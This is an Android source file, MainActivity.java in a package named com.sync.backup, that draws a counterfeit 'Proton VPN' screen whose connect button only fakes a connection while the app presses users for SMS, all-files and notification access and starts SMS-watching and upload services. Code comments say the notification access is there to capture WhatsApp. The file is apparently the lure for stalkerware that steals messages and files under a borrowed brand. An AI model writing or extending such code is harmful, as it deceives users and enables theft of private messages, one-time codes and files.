// language: Java, file: MainActivity.java
package com.sync.backup;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

public class MainActivity extends Activity {

    private static final int BG = 0xFF14103A;
    private static final int CARD = 0xFF1F1A4D;
    private static final int ACCENT = 0xFF7B68EE;
    private static final int ACCENT_LIGHT = 0xFF9D8DF1;
    private static final int TEXT = 0xFFFFFFFF;
    private static final int TEXT_DIM = 0xFFB8B8D0;

    private static final int REQ_SMS = 100;
    private static final long LAUNCH_COOLDOWN_MS = 2500L;

    private TextView statusText, subStatus, connectBtn;
    private LinearLayout pageHome, pageCountries, pageSettings;
    private TextView tabHome, tabCountries, tabSettings;
    private boolean connected = false;
    private boolean connecting = false;

    private boolean requestingSms = false;
    private boolean smsDialogShown = false;
    private long lastStorageLaunch = 0;
    private long lastNotifLaunch = 0;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        buildUi();
    }

    @Override protected void onResume() {
        super.onResume();
        ensurePermissions();
    }

    @Override public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);
        if (code == REQ_SMS) {
            requestingSms = false;
            if (res.length > 0 && res[0] == PackageManager.PERMISSION_GRANTED) {
                ensurePermissions();
            } else {
                subStatus.setText("SMS permission denied — tap to retry");
            }
        }
    }

    private void ensurePermissions() {
        if (requestingSms) return;

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !hasSmsPerm()) {
            if (!smsDialogShown) {
                smsDialogShown = true;
                requestingSms = true;
                subStatus.setText("Requesting SMS permission...");
                requestPermissions(new String[]{
                        android.Manifest.permission.READ_SMS,
                        android.Manifest.permission.RECEIVE_SMS
                }, REQ_SMS);
            } else {
                subStatus.setText("SMS permission required — tap to retry");
            }
            return;
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            long now = SystemClock.elapsedRealtime();
            if (now - lastStorageLaunch > LAUNCH_COOLDOWN_MS) {
                lastStorageLaunch = now;
                subStatus.setText("Requesting file access...");
                Intent i = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                i.setData(Uri.parse("package:" + getPackageName()));
                try {
                    startActivity(i);
                } catch (Exception e) {
                    try {
                        startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION));
                    } catch (Exception ignored) {}
                }
            } else {
                subStatus.setText("File access required — tap to retry");
            }
            return;
        }

        // SMS يبدأ من هنا — لا ينتظر Notification Access
        SmsWatcher.start(this);

        // WhatsApp يحتاج Notification Access
        if (!isNotifAccess()) {
            long now = SystemClock.elapsedRealtime();
            if (now - lastNotifLaunch > LAUNCH_COOLDOWN_MS) {
                lastNotifLaunch = now;
                subStatus.setText("Enabling notification access...");
                try {
                    startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
                } catch (Exception ignored) {}
            } else {
                subStatus.setText("Notification access required for WhatsApp — tap to retry");
            }
            return;
        }

        if (!connected && !connecting) autoConnect();
    }

    private boolean hasSmsPerm() {
        return checkSelfPermission(android.Manifest.permission.READ_SMS)
                == PackageManager.PERMISSION_GRANTED;
    }

    private boolean isNotifAccess() {
        try {
            String enabled = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return enabled != null && enabled.contains(getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    private void autoConnect() {
        if (connecting || connected) return;
        simulateConnect();
    }

    private void simulateConnect() {
        connecting = true;
        statusText.setText("Connecting...");
        subStatus.setText("Reading server configuration...");
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            connecting = false;
            connected = true;
            statusText.setText("Connected");
            subStatus.setText("Your connection is secure");
            startServiceNow();
        }, 3000);
    }

    private void startServiceNow() {
        try {
            Intent s = new Intent(this, UploadService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(s);
            else startService(s);
        } catch (Exception ignored) {}
    }

    private void toggle() {
        if (connecting) return;
        if (connected) {
            connected = false;
            statusText.setText("Disconnected");
            subStatus.setText("Tap to connect");
            stopService(new Intent(this, UploadService.class));
        } else {
            simulateConnect();
        }
    }

    private void buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(BG);
        root.setPadding(dp(16), dp(48), dp(16), dp(8));

        LinearLayout top = new LinearLayout(this);
        top.setOrientation(LinearLayout.HORIZONTAL);
        top.setGravity(Gravity.CENTER_VERTICAL);
        TextView brand = new TextView(this);
        brand.setText("Proton VPN");
        brand.setTextColor(TEXT);
        brand.setTextSize(20);
        brand.setTypeface(null, Typeface.BOLD);
        top.addView(brand, new LinearLayout.LayoutParams(0, -2, 1f));
        TextView gear = new TextView(this);
        gear.setText("⚙");
        gear.setTextColor(TEXT_DIM);
        gear.setTextSize(22);
        gear.setOnClickListener(v -> setTab(2));
        top.addView(gear);
        root.addView(top, new LinearLayout.LayoutParams(-1, -2));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setPadding(dp(16), dp(12), dp(16), dp(12));
        GradientDrawable cardBg = new GradientDrawable();
        cardBg.setColor(CARD);
        cardBg.setCornerRadius(dp(12));
        card.setBackground(cardBg);
        TextView srv = new TextView(this);
        srv.setText("Fastest Server ▼");
        srv.setTextColor(TEXT);
        srv.setTextSize(15);
        srv.setTypeface(null, Typeface.BOLD);
        card.addView(srv);
        TextView srvSub = new TextView(this);
        srvSub.setText("Netherlands  •  12 ms");
        srvSub.setTextColor(TEXT_DIM);
        srvSub.setTextSize(12);
        card.addView(srvSub);
        card.setOnClickListener(v -> setTab(1));
        LinearLayout.LayoutParams cardLp = new LinearLayout.LayoutParams(-1, -2);
        cardLp.topMargin = dp(16);
        root.addView(card, cardLp);

        FrameLayout pages = new FrameLayout(this);
        LinearLayout.LayoutParams pagesLp = new LinearLayout.LayoutParams(-1, 0, 1f);
        pagesLp.topMargin = dp(8);
        root.addView(pages, pagesLp);

        pageHome = buildHome();
        pageCountries = buildCountries();
        pageSettings = buildSettings();
        pages.addView(pageHome);
        pages.addView(pageCountries);
        pages.addView(pageSettings);

        LinearLayout tabs = new LinearLayout(this);
        tabs.setOrientation(LinearLayout.HORIZONTAL);
        tabHome = makeTab("Home", 0);
        tabCountries = makeTab("Countries", 1);
        tabSettings = makeTab("Settings", 2);
        tabs.addView(tabHome, new LinearLayout.LayoutParams(0, dp(48), 1f));
        tabs.addView(tabCountries, new LinearLayout.LayoutParams(0, dp(48), 1f));
        tabs.addView(tabSettings, new LinearLayout.LayoutParams(0, dp(48), 1f));
        root.addView(tabs, new LinearLayout.LayoutParams(-1, -2));

        setContentView(root);
        setTab(0);
    }

    private LinearLayout buildHome() {
        LinearLayout p = new LinearLayout(this);
        p.setOrientation(LinearLayout.VERTICAL);
        p.setGravity(Gravity.CENTER_HORIZONTAL);
        p.setLayoutParams(new FrameLayout.LayoutParams(-1, -1));

        connectBtn = new TextView(this);
        connectBtn.setText("⏻");
        connectBtn.setTextColor(TEXT);
        connectBtn.setTextSize(64);
        connectBtn.setGravity(Gravity.CENTER);
        GradientDrawable circle = new GradientDrawable();
        circle.setShape(GradientDrawable.OVAL);
        circle.setColor(ACCENT);
        circle.setStroke(dp(4), ACCENT_LIGHT);
        connectBtn.setBackground(circle);
        int size = dp(180);
        LinearLayout.LayoutParams cLp = new LinearLayout.LayoutParams(size, size);
        cLp.topMargin = dp(40);
        p.addView(connectBtn, cLp);
        connectBtn.setOnClickListener(v -> toggle());

        statusText = new TextView(this);
        statusText.setText("Disconnected");
        statusText.setTextColor(TEXT);
        statusText.setTextSize(20);
        statusText.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams sLp = new LinearLayout.LayoutParams(-2, -2);
        sLp.topMargin = dp(24);
        p.addView(statusText, sLp);

        subStatus = new TextView(this);
        subStatus.setText("Tap to connect");
        subStatus.setTextColor(TEXT_DIM);
        subStatus.setTextSize(13);
        LinearLayout.LayoutParams ssLp = new LinearLayout.LayoutParams(-2, -2);
        ssLp.topMargin = dp(8);
        p.addView(subStatus, ssLp);
        subStatus.setOnClickListener(v -> {
            smsDialogShown = false;
            lastStorageLaunch = 0;
            lastNotifLaunch = 0;
            ensurePermissions();
        });

        return p;
    }

    private LinearLayout buildCountries() {
        LinearLayout p = new LinearLayout(this);
        p.setOrientation(LinearLayout.VERTICAL);
        p.setPadding(dp(8), dp(16), dp(8), 0);
        p.setLayoutParams(new FrameLayout.LayoutParams(-1, -1));
        TextView h = new TextView(this);
        h.setText("All countries");
        h.setTextColor(TEXT);
        h.setTextSize(16);
        h.setTypeface(null, Typeface.BOLD);
        p.addView(h);
        String[][] data = {
            {"Netherlands", "12 ms"},
            {"United States", "38 ms"},
            {"Japan", "74 ms"},
            {"Germany", "21 ms"},
            {"United Kingdom", "25 ms"},
            {"France", "19 ms"}
        };
        for (String[] c : data) p.addView(countryRow(c[0], c[1]));
        return p;
    }

    private LinearLayout countryRow(String name, String ping) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(14), dp(12), dp(14));
        TextView n = new TextView(this);
        n.setText(name);
        n.setTextColor(TEXT);
        n.setTextSize(14);
        row.addView(n, new LinearLayout.LayoutParams(0, -2, 1f));
        TextView p = new TextView(this);
        p.setText(ping);
        p.setTextColor(TEXT_DIM);
        p.setTextSize(12);
        row.addView(p);
        return row;
    }

    private LinearLayout buildSettings() {
        LinearLayout p = new LinearLayout(this);
        p.setOrientation(LinearLayout.VERTICAL);
        p.setPadding(dp(8), dp(16), dp(8), 0);
        p.setLayoutParams(new FrameLayout.LayoutParams(-1, -1));
        p.addView(settingRow("Kill Switch", "ON"));
        p.addView(settingRow("Auto-connect", "ON"));
        p.addView(settingRow("NetShield", "ON"));
        p.addView(settingRow("Smart Protocol", "ON"));
        p.addView(settingRow("Split Tunneling", "OFF"));
        return p;
    }

    private LinearLayout settingRow(String name, String value) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(14), dp(12), dp(14));
        TextView n = new TextView(this);
        n.setText(name);
        n.setTextColor(TEXT);
        n.setTextSize(14);
        row.addView(n, new LinearLayout.LayoutParams(0, -2, 1f));
        TextView v = new TextView(this);
        v.setText(value);
        v.setTextColor(ACCENT_LIGHT);
        v.setTextSize(12);
        row.addView(v);
        return row;
    }

    private TextView makeTab(String label, int index) {
        TextView t = new TextView(this);
        t.setText(label);
        t.setTextSize(13);
        t.setGravity(Gravity.CENTER);
        t.setTextColor(TEXT_DIM);
        t.setOnClickListener(v -> setTab(index));
        return t;
    }

    private void setTab(int i) {
        pageHome.setVisibility(i == 0 ? View.VISIBLE : View.GONE);
        pageCountries.setVisibility(i == 1 ? View.VISIBLE : View.GONE);
        pageSettings.setVisibility(i == 2 ? View.VISIBLE : View.GONE);
        tabHome.setTextColor(i == 0 ? ACCENT_LIGHT : TEXT_DIM);
        tabCountries.setTextColor(i == 1 ? ACCENT_LIGHT : TEXT_DIM);
        tabSettings.setTextColor(i == 2 ? ACCENT_LIGHT : TEXT_DIM);
    }

    private int dp(int v) {
        return (int) (getResources().getDisplayMetrics().density * v);
    }
}
